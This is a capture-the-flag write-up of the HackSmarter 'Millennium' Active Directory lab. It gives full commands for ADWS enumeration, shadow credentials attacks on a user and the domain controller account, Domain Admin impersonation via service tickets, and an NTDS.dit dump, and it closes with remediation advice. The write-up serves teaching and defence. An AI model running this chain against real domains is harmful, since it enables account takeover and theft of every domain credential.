+++
date = '2026-12-14T19:45:01+03:00'
draft = false
title = 'Millennium — HackSmarter'
tags = ["HackSmarter", "Windows", "Active Directory", "Medium", "ADWS", "SOAPy", "BloodHound", "Shadow Credentials", "Certipy", "Kerberos", "Privilege Escalation", "WinRM", "NTDS.dit", "CTF Writeup"]
feature = 'feature.png'
showTableOfContents = true
+++

## Overview

Millennium is a medium HackSmarter lab built around an assumed breach of the `MILLENNIUM.CORP` domain. The company had hardened SMB and LDAP after a previous assessment, so I needed an alternative route to enumerate Active Directory. I found Active Directory Web Services (ADWS) on port 9389 and used SOAP-based queries instead of LDAP to map the domain. BloodHound data revealed two abusable ACL edges: `GenericAll` over the user `Sully` and `GenericWrite` over `DC01$`. I performed a shadow credentials attack against both accounts, used the resulting certificates to authenticate, impersonated a Domain Admin through a service ticket, and finished by dumping `NTDS.dit` after lifting the SMB firewall restriction.

## Step 1: Reconnaissance and Enumeration

I was placed inside the network with the provided `tester` credentials and scanned the domain controller at 10.1.248.5.

```
nmap -sV -sC -p- 10.1.248.5
```

```
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: MILLENNIUM.CORP, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
```

**Key Findings:**

- The domain was `MILLENNIUM.CORP`, with the domain controller `DC01.MILLENNIUM.CORP`.
- Standard AD ports were present, but share enumeration and LDAP queries produced nothing useful with `tester`.
- WinRM was open but `tester` lacked the required privilege.
- Port 9389 (ADWS / .NET Message Framing) was the unusual service that became the way in.

I confirmed that the credentials were valid but not sufficient for WinRM.

```
nxc winrm 10.1.248.5 -u tester -p '<REDACTED>'
```

![](winrm-privilege-check.png)

The same credentials validated over RDP, though that did not guarantee interactive access.

```
nxc rdp 10.1.248.5 -u tester -p '<REDACTED>'
```

![](rdp-credential-check.png)

My direct RDP attempt failed, so I went back to the port scan and focused on port 9389.

![](rdp-access-failed.png)

ADWS exposes the same directory data as LDAP, but the queries travel as SOAP over `Net.TCP`. That made it an ideal reconnaissance channel given the LDAP restrictions, and any authenticated domain user can query it.

![](port-9389-discovery.png)

## Step 2: Directory Enumeration Over ADWS

I installed **SOAPy** to query ADWS directly.

```
pipx install git+https://github.com/logangoins/SOAPy
```

I used it to dump domain users with the `tester` credentials.

```
SOAPy MILLENNIUM.CORP/tester:'<REDACTED>'@10.1.248.5 --users
```

![](soapy-users.png)

I reviewed the collected objects with `SOAPy --show`.

```
SOAPy --show
```

![](soapy-show.png)

The dump returned six objects with the attributes that matter for attack-path mapping. The key records were:

```
name: Administrator
description: Built-in account for administering the computer/domain
memberOf: CN=Group Policy Creator Owners,... CN=Domain Admins,... CN=Enterprise Admins,... CN=Schema Admins,...
sAMAccountName: Administrator
objectSid: S-1-5-21-1691246242-3114514786-1121500304-500
--------------------
name: krbtgt
description: Key Distribution Center Service Account
servicePrincipalName: kadmin/changepw
sAMAccountName: krbtgt
objectSid: S-1-5-21-1691246242-3114514786-1121500304-502
--------------------
name: tester
distinguishedName: CN=tester,OU=Vendors,OU=Departments,DC=MILLENNIUM,DC=CORP
sAMAccountName: tester
userPrincipalName: tester@MILLENNIUM.CORP
objectSid: S-1-5-21-1691246242-3114514786-1121500304-1105
--------------------
name: ATHENA
department: ITOps
description: Tier0 Account for domain administration
memberOf: CN=Domain Admins,CN=Users,DC=MILLENNIUM,DC=CORP
sAMAccountName: ATHENA
objectSid: S-1-5-21-1691246242-3114514786-1121500304-1106
--------------------
name: Sully
department: ITOps
description: Junior System Admin
sAMAccountName: Sully
objectSid: S-1-5-21-1691246242-3114514786-1121500304-1107
```

Since ADWS exposes the whole directory, I used `adwsdomaindump` to produce BloodHound-ingestible data instead of relying on LDAP. My first command used forward slashes in the username and failed; switching to the domain backslash form fixed it.

```
adwsdomaindump -u 'MILLENNIUM.CORP/tester' -p '<REDACTED>' \
  DC01.MILLENNIUM.CORP --all --bloodhound -o ./out
```

![](adwsdomaindump-failed.png)

```
adwsdomaindump -u 'MILLENNIUM.CORP\tester' -p '<REDACTED>' \
  DC01.MILLENNIUM.CORP --all --bloodhound -o ./out
```

![](adwsdomaindump-success.png)

The output folder contained the JSON files ready for BloodHound ingestion.

![](bloodhound-files.png)

## Step 3: First Shadow Credential Attack — Sully

In BloodHound I saw that `tester` had outbound object control over the user `Sully`, specifically `GenericAll`. That edge was enough to perform a shadow credentials attack and take over the account.

![](genericall-sully.png)

I used SOAPy to add a shadow credential targeting `Sully`.

```
SOAPy MILLENNIUM.CORP/tester:'<REDACTED>'@DC01.MILLENNIUM.CORP \
  --shadow-creds add --shadow-target sully
```

![](shadow-creds-sully.png)

I took the resulting PFX file and used **Certipy** to authenticate as `Sully` and recover the account hash.

```
certipy-ad auth -pfx Az2qfES7.pfx -password '<REDACTED>' \
  -dc-ip 10.1.248.5 -domain MILLENNIUM.CORP -username sully
```

![](sully-hash.png)

I verified the recovered hash by authenticating to RDP as `Sully`.

```
nxc rdp 10.1.248.5 -u sully -H '<REDACTED>'
```

![](sully-rdp.png)

## Step 4: Second Shadow Credential Attack — DC01$

`Sully` also had outbound object control, and the important edge was `GenericWrite` over the domain controller. That attribute allowed another shadow credentials attack, this time against the `DC01$` machine account.

![](genericwrite-dc.png)

Because I already had `Sully`'s ccache file, I used Kerberos authentication for the SOAPy call.

```
export KRB5CCNAME=sully.ccache
```

```
SOAPy MILLENNIUM.CORP/sully@DC01.MILLENNIUM.CORP -k \
  --shadow-creds add --shadow-target 'DC01$'
```

![](shadow-creds-dc01.png)

I requested the machine account ccache with the new PFX certificate.

```
certipy-ad auth -pfx o2zSfWMR.pfx -password '<REDACTED>' \
  -dc-ip 10.1.248.5 -domain MILLENNIUM.CORP -username DC01$
```

![](dc01-hash.png)

## Step 5: Impersonating a Domain Admin

With the `DC01$` service ticket material, I requested a service ticket impersonating `athena`.

```
impacket-getST -spn HTTP/DC01.MILLENNIUM.CORP -impersonate athena \
  -dc-ip 10.1.248.5 -k -no-pass 'MILLENNIUM.CORP/DC01$' -self \
  -altservice HTTP/DC01.MILLENNIUM.CORP
```

![](getst-athena.png)

`athena` was a Tier 0 account in the ITOps department and a member of Domain Admins.

![](athena-domain-admin.png)

I loaded the resulting ccache and used it to open a WinRM session as `athena`.

```
export KRB5CCNAME=athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache
```

```
evil-winrm -i DC01.MILLENNIUM.CORP -r MILLENNIUM.CORP
```

![](evil-winrm-athena.png)

## Step 6: Domain Compromise

As a domain administrator, I inspected the SMB firewall rule that had been blocking the traditional attack path.

```
Get-NetFirewallRule -DisplayName "File and Printer Sharing (SMB-In)" | Get-NetFirewallAddressFilter | Select LocalAddress, RemoteAddress
```

![](smb-firewall-rule.png)

I removed the restriction and used the now-accessible SMB service with my Kerberos ticket to dump the domain database.

```
nxc smb DC01.MILLENNIUM.CORP --use-kcache --ntds
```

![](ntds-dump.png)

## Conclusion

This lab showed that restricting SMB and LDAP does not close the underlying attack paths when ADWS remains open:

1. Valid low-privilege credentials were confirmed over RDP but not WinRM.
2. ADWS on port 9389 provided an unmonitored LDAP alternative through SOAPy.
3. `adwsdomaindump` produced BloodHound data over ADWS, revealing `GenericAll` on `Sully` and `GenericWrite` on `DC01$`.
4. Two shadow credentials attacks yielded certificates for `Sully` and the domain controller machine account.
5. A service ticket impersonating the Domain Admin `athena` granted WinRM access.
6. Lifting the SMB firewall restriction allowed a full `NTDS.dit` dump.

To secure the environment, the following remediations are recommended:

- **Restrict ADWS** to authorized management hosts and monitor SOAP traffic on port 9389; treat it as equivalent to LDAP for detection coverage.
- **Audit ACLs continuously** and remove `GenericAll` / `GenericWrite` edges, especially those reachable from low-privilege accounts and vendors.
- **Harden certificate services** by restricting enrollment rights, enabling strong mapping, and monitoring for unexpected certificate issuance to user and machine accounts.
- **Protect privileged accounts** with tiered administration and require strong authentication for Tier 0 identities such as `athena`.
- **Monitor Kerberos activity** for anomalous service ticket requests and `S4U2self` impersonation patterns.
- **Keep SMB restrictions enforced** at the host and network layer, and alert on firewall rule changes made by privileged accounts.
- **Detect NTDS.dit extraction** attempts and restrict domain controller access to dedicated administrative jump hosts.
